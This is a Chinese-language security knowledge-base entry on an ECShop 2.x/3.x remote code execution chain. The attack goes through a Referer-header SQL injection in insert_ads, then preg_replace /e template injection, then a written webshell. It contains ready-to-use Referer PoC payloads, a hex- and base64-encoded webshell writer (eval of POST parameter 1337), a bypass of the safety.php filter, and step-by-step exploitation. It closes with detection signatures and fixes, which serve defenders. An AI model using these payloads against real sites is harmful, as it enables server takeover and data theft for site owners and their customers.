---
id: web-php-rce-ecshop-referer-insert-ads-position-style-preg-replace-e-getshell
title: ECShop 前台 insert_ads Referer 注入 getshell：union select 伪造 position_id 与 position_style，模板 {$...} 经 preg_replace /e 的 select() 单引号逃逸 assert 写 webshell（3.x 拆 union/select 绕 safety.php，RCE 限 PHP < 5.3.0）
type: scenario
domain: web
path: web/php/rce
technique: ecshop-insert-ads-referer-union-position-style-preg-replace-e-rce
tags:
- php
- ecshop
- sqli
- union-select
- preg-replace
- e-modifier
- template-injection
- getshell
- filter-bypass
- referer
- unserialize
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
affected_versions: ECShop 2.x（原文以 2.7.3 为例）；ECShop 3.x（原文以 3.0.0 为例，RCE 需 PHP < 5.3.0）；原文称 3.6 已修复
verification:
  verified_by: verifier-V1432
  verified_at: '2026-12-20T16:55:35+08:00'
  notes: 已对照原文及 17 张图核对：insert_ads SQL 拼接(id/num)、Referer 序列化数组前缀(2.x 554fcae.../3.x 45ea20...)、lib_insert.php position_id!=arr[id] 校验、fetch(str:)→_eval→fetch_str preg_replace /e、select/get_val/make_var 单引号逃逸、_eval eval(?>trim)、base64 解码=file_put_contents(1.php)、safety.php 正则与 union/* + */ select 拆分绕过、3.x version_compare PHP<5.3.0 门与 else include(patch)、3.6 intval 修复(被注释)均与原文一致；已修正 make_var 为 this->_var、3.x else 分支为 include(patch) 补丁实现；未实测
url: /docs/web/php/rce/web-php-rce-ecshop-referer-insert-ads-position-style-preg-replace-e-getshell/
draft: false
kb_aliases:
- ECShop getshell
- ECShop Referer 注入 RCE
- ECShop preg_replace /e
- ecshop insert_ads position_style
- ECShop union select position_style
- ECShop 3.x safety.php 绕过
- 554fcae493e564ee0dc75bdf2ebf94caads
- 45ea207d7a2b68c49582d2d22adf953aads
- '{$asd''] assert base64_decode'
---

## 一句话结论

ECShop 前台会把 Referer 里「固定 hash + PHP 序列化数组」交给广告位函数 `insert_ads($arr)`，`$arr['id']`/`$arr['num']` 原样拼进 SQL 可注入；要 getshell 而不是只读数据，需用 `union select` 伪造一行：第 2 列 `position_id` 取值等于 `$arr['id']`（`id` 取 `'/*`，列值 `0x272f2a` 即 `'/*`）以通过 `$row['position_id'] != $arr['id']` 校验，第 9 列 `position_style` 为 `{$asd'];assert(base64_decode('...'));//}xxx`；随后 `smarty->fetch()` → `fetch_str()` 的 `preg_replace("/{([^\}\{\n]*)}/e", "\$this->select('\\1');", ...)` 把标签内容塞进 `select('$tag')` 的单引号，`$asd'];assert(...);//` 逃逸后 `assert(base64_decode(...))` 执行 `file_put_contents('1.php','<?php eval($_POST[1337]); ?>')`。ECShop 3.x 多了 `includes/safety.php` 正则过滤与 fetch_str 的 `version_compare(PHP_VERSION,'5.3.0','<')` 门：把 `union`/`select` 拆到 `id`（`' union/*`）和 `num`（`*/ select ...`）两个参数可绕过 `union select` 正则、payload 十六进制编码可绕关键字正则，但 RCE 只在 PHP < 5.3.0 成立。

## 原理

- **入口**：请求头 `Referer: <32位hash>ads|a:2:{s:3:"num";...;s:2:"id";...;}` 中 `|` 后的 PHP 序列化数组会被 ECShop 还原成 `$arr` 传给 `insert_ads`（2.x 前缀 `554fcae493e564ee0dc75bdf2ebf94caads`，3.x 前缀 `45ea207d7a2b68c49582d2d22adf953aads`）。
- **SQL 拼接**：`insert_ads($arr)` 构造
  `SELECT a.ad_id, a.position_id, a.media_type, a.ad_link, a.ad_code, a.ad_name, p.ad_width, p.ad_height, p.position_style, RAND() AS rnd FROM ecs_ad AS a LEFT JOIN ecs_ad_position AS p ON a.position_id = p.position_id WHERE enabled = 1 AND start_time <= '$time' AND end_time >= '$time' AND a.position_id = '" . $arr['id'] . "' ORDER BY rnd LIMIT " . $arr['num']`。`id` 在单引号内未转义，`num` 直接拼进 LIMIT，两处都可注入（2.7.3 查询共 10 列）。
- **为什么只用一个 `#` 不能 getshell**：循环里有 `if ($row['position_id'] != $arr['id']) { continue; }`——只有结果行的 `position_id` 等于攻击者传入的 `$arr['id']` 才会继续 `$position_style = $row['position_style']` 并调用 `$GLOBALS['smarty']->fetch(...)`。在 `id` 里写 `1' and updatexml(...)#` 时，`$arr['id']` 是整串注入文本，而 `$row['position_id']` 是库里查出的字符串（如 `'1'`），弱比较也不可能相等（`$row['position_id']` 类型为字符串），所以不会进入模板解析。
- **union select 让 position_id 对上**：`id = '/*`，`num = */ union select 1,0x272f2a,3,4,5,6,7,8,0x<position_style hex>,10-- -`。拼起来为 `... a.position_id = ''/*' ORDER BY rnd LIMIT */ union select ...`——`/*` 与 `*/` 正好把 `ORDER BY rnd LIMIT` 注释掉。union 行第 2 列 `0x272f2a` = `'/*` 等于 `$arr['id']`，校验通过；第 9 列 `position_style` 为十六进制编码的模板串（绕开引号/特殊字符）。
- **模板 /e 代码执行**：`fetch()` 对 `str:` 前缀走 `_eval($this->fetch_str(substr($filename, 4)))`（ECShop 源码这一调用为 `fetch('str:' . $position_style)`，`str:` 前缀才会进入 `_eval`；原文截图简写为 `fetch($position_style)`）。`fetch_str()` 用 `preg_replace("/{([^\}\{\n]*)}/e", "\$this->select('\\1');", $source)` 处理 `{...}` 标签，`\1` 是 `$asd'];assert(base64_decode('...'));//`，替换后变成 `$this->select('$asd'];assert(base64_decode('...'));//');`。
- **select()/get_val()/make_var() 再拼一刀**：`select($tag)` 返回 `'<?php echo ' . $this->get_val(substr($tag, 1)) . '; ?>'`；`get_val` → `make_var` 在值不含 `.` 时生成 `$p = '$this->_var[\'' . $val . '\']'`，最终字符串为 `<?php echo $this->_var['asd'];assert(base64_decode('...'));//']; ?>`——`$this->_var['asd']` 后面的 `assert(...)` 被 `_eval` 的 `eval('?>' . trim($content))` 执行。
- **写马内容**：`base64_decode('ZmlsZV9wdXRfY29udGVudHMoJzEucGhwJywnPD9waHAgZXZhbCgkX1BPU1RbMTMzN10pOyA/Picp')` = `file_put_contents('1.php','<?php eval($_POST[1337]); ?>')`，落地后访问 `1.php`、POST 1337 即可命令执行。
- **ECShop 3.x 的差异**：
  - 新增 `includes/safety.php`，对 GET/POST/COOKIE/REFERER/SERVER 做正则过滤（XSS 与 SQL：`set`、`concat`、`information_schema.`、`select from`、`union select`、`updatexml` 等）。payload 里 position_style 是十六进制、不含明文字符串，正则匹配不到；唯一会命中的是 `union select`，于是把 `union` 放 `id`、`select` 放 `num`，中间用 `/*` 和 `*/` 隔开：`id = ' union/*`、`num = */ select 1,0x2720756e696f6e2f2a,3,4,5,6,7,8,0x<hex>,10-- -`（`0x2720756e696f6e2f2a` = `' union/*`），拼出 `union/* ... */ select`，连续的 `union select` 正则匹配不到。
  - 但 `select from` 仍会被拦，所以 3.x 上这条链能写马、却做不了 `select ... from` 的爆库爆表。
  - `fetch_str` 从 3.0.0 起在返回前多了一个判断：`if (!function_exists('version_compare') || version_compare(PHP_VERSION, '5.3.0', '<'))` 才走 /e 的 `preg_replace`，否则 `return include(ROOT_PATH.'includes'.DIRECTORY_SEPARATOR.'patch…')`（补丁实现分支）——所以 3.x 的 RCE 只在 PHP < 5.3.0 成立（原文在 PHP 5.2.17 实测可写 webshell，PHP >= 5.3.0 写不了）。
- **旧 payload 的局限**：公开最早的 `num = 0,1 procedure analyse(extractvalue(rand(),concat(0x7e,version())),1)-- -` 在 MySQL 5.5.41 上 extractvalue 里可带子查询，但作者在 5.5.53 实测报 1064（`procedure analyse` 里不能再套 select），且只能报错不能爆表名；于是改用 `id` 处 `#` 注释的 `updatexml(1,make_set(3,'~',(select ...)),1)` 报错注入，或 `id` 取 `' /*`、`num` 取 `*/ and ...` 拆分同时利用两个参数。
- **3.6 修复**：`insert_ads` 开头加了 `$arr['num'] = intval($arr['num']); $arr['id'] = intval($arr['id']);`，注入点消失；原文指出某文章称 3.6.x 仍受影响，是因为把这两行修复合入代码注释掉再测的（属人为回退，不是真实 0day）。

## 触发条件

- 目标为 ECShop 2.x（原文以 2.7.3 为例）或 3.x（原文以 3.0.0 为例），且页面会走到广告位 `insert_ads`（首页等展示广告位）。
- 攻击者可控制请求的 `Referer` 头（浏览器访问或抓包改包）。
- 2.x：PHP 5.x（`preg_replace` 的 /e 可用）；MySQL 支持 UNION 且列数与当前版本查询一致（2.7.3 为 10 列）。
- 3.x：还需 PHP < 5.3.0，且绕过 `includes/safety.php` 的正则。
- 无 WAF 拦截 Referer 中的序列化数组、union payload 与 `assert` 关键字。

## 利用步骤

1. 确认版本与 Referer 前缀（2.x：`554fcae493e564ee0dc75bdf2ebf94caads|`；3.x：`45ea207d7a2b68c49582d2d22adf953aads|`，原文 3.x payload 尾部还带 `...adsa` 收尾）。
2. 先用报错注入确认可注入与列数：`id = 1' and updatexml(1,make_set(3,'~',(select 1)),1)#`，或 `id = ' /*` + `num = */ and updatexml(...)` 拆分。
3. 构造 union getshell payload：`id = '/*`，`num = */ union select 1,0x272f2a,3,4,5,6,7,8,0x<hex>{$asd'];assert(base64_decode('...'));//}xxx,10-- -`；`0x272f2a`（`'/*`）与 `$arr['id']` 相同，通过 position_id 校验。
4. 发送请求后 `fetch` → `fetch_str` 的 /e → `select()`/`make_var()` 单引号逃逸 → `assert(base64_decode(...))` 执行 `file_put_contents('1.php','<?php eval($_POST[1337]); ?>')`。
5. 访问 `/1.php`，POST `1337=...` 执行命令。
6. 3.x：改用 `id = ' union/*` + `num = */ select ...` 的拆分 payload（position_style 仍为十六进制），并确认 PHP < 5.3.0。

## PoC

```http
# ECShop 2.x（2.7.3）前台 Referer 注入 → preg_replace /e 写 webshell
Referer: 554fcae493e564ee0dc75bdf2ebf94caads|a:2:{s:3:"num";s:280:"*/ union select 1,0x272f2a,3,4,5,6,7,8,0x7b24617364275d3b617373657274286261736536345f6465636f646528275a6d6c735a56397764585266593239756447567564484d6f4a7a4575634768774a79776e50443977614841675a585a686243676b58314250553152624d544d7a4e3130704f79412f506963702729293b2f2f7d787878,10-- -";s:2:"id";s:3:"'/*";}
```

```http
# ECShop 3.x（3.0.0）拆 union/select 绕过 safety.php（需 PHP < 5.3.0）
Referer: 45ea207d7a2b68c49582d2d22adf953aads|a:2:{s:3:"num";s:286:"*/ select 1,0x2720756e696f6e2f2a,3,4,5,6,7,8,0x7b24617364275d3b617373657274286261736536345f6465636f646528275a6d6c735a56397764585266593239756447567564484d6f4a7a4575634768774a79776e50443977614841675a585a686243676b58314250553152624d544d7a4e3130704f79412f506963702729293b2f2f7d787878,10-- -";s:2:"id";s:9:"' union/*";}45ea207d7a2b68c49582d2d22adf953aadsa
```

```text
# 关键片段解码
0x272f2a                 = '/*            （让 union 行 position_id 等于 $arr['id']）
0x2720756e696f6e2f2a     = ' union/*     （3.x：id 与 union 行 position_id 的取值）
0x7b24...787878          = {$asd'];assert(base64_decode('ZmlsZV9wdXRfY29udGVudHMoJzEucGhwJywnPD9waHAgZXZhbCgkX1BPU1RbMTMzN10pOyA/Picp'));//}xxx
base64_decode(...)       = file_put_contents('1.php','<?php eval($_POST[1337]); ?>')
```

说明：仅用于授权测试；落地文件名 `1.php` 与密码参数 `1337` 可自行替换；3.x payload 末尾的 `45ea207d7a2b68c49582d2d22adf953aadsa` 为原文原样。

## 变体与关联

- 同入口的 SQL 注入卡：[[web-generic-sqli-ecshop-insert-ads-referer-updatexml-admin-credential]]（同一 Referer 序列化数组入口，用 updatexml 报错读 `ecs_admin_user` 管理员与 salt → 登录后台 → INTO OUTFILE 写马；该卡原文说明公开 RCE payload 在其目标因引号闭合没打通，本卡是 RCE 链条本身）。
- 模板 /e 代码执行原理：[[web-php-rce-preg-replace-e-modifier-case-insensitive-blacklist-bypass]]；CmsEasy 同类模板占位符 /e：[[web-php-rce-cmseasy-getform-template-placeholder-eval]]。
- 变体：`num = 0,1 procedure analyse(extractvalue(rand(),concat(0x7e,version())),1)-- -` 旧 payload（作者实测 MySQL 5.5.41 可带子查询、5.5.53 报 1064，只报错）。
- 变体：`updatexml(1,make_set(3,'~',(select ...)),1)` 报错读表名/列名（`id` 处 `#` 注释，或 `id` 取 `' /*`、`num` 取 `*/ and ...`）。
- 边界：ECShop 3.6 已在 `insert_ads` 对 id/num 做 intval 修复，网传 3.6.x 可用是注释掉修复行的人为版本；3.x 且 PHP >= 5.3.0 时 fetch_str 不走 /e；3.x 的 `select from` 被 safety.php 拦（不能爆库表）；WAF/日志过滤 Referer 序列化结构时失效。

## 检测与防御

- 检测：Referer 中出现 `<32位hex>ads|a:` 的序列化数组；`0x7b24617364`、`assert(base64_decode`、`union/*`、`*/ select`、`procedure analyse`、`updatexml`、`make_set` 等片段；Web 根目录新增 `1.php` 等短名 PHP 文件；随后对 `/1.php` 的 POST 访问。
- 防御：升级到 ECShop 3.6+（或给 `insert_ads` 的 `$arr['id']`/`$arr['num']` 做 intval/参数化）；PHP 升级到 7+（/e 已移除）；WAF 拦截 Referer 中的 PHP 序列化数组；`safety.php` 的正则只能当补充，不要依赖关键字过滤。
